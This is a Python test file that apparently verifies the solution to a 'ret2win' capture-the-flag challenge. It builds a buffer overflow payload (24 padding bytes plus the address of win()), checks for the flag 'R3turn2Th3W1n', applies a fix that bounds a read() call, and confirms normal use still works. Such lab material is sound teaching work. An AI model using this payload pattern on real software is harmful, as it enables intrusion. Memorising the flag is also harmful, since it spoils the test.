"""Prove the documented solution (solution.md): the payload reaches its goal,
the documented fix stops it, and normal use still works after it.

Spoilers: the payload, the flag and the fix are exactly the ones documented
in solution.md.
"""
import unittest

from elf import little_endian, symbol_addr
from solution import NativeSolution


class Ret2winSolution(NativeSolution, unittest.TestCase):
    def test_documented_solution(self):
        binary = self.fetch("ret2win")
        win = symbol_addr(binary, "win")
        self.assertIsNotNone(win, "win() not found in the binary")
        payload = b"A" * 24 + little_endian(win)
        attack = {"payload_hex": payload.hex()}

        with self.subTest("the documented attack reaches its documented goal"):
            text = self.shows("You reached", "", attack)
            self.assertIn("R3turn2Th3W1n", text)

        with self.subTest("the documented fix stops the same attack"):
            fix = self.shipped("critical.c").replace(
                "read(0, buf, sizeof(struct msg));",
                "read(0, buf, sizeof buf);",
            )
            self.save_fix(fix)

            def stopped():
                return "The program returned normally." in self.page("", attack)

            self.until(stopped, "the fix does not stop the payload")
            self.assertNotIn("R3turn2Th3W1n", self.page("", attack))

        with self.subTest("normal use still works after the fix"):
            text = self.shows("The program returned normally.", "",
                              {"payload_hex": b"short".hex()})
            self.assertIn("ret2win: ", text)
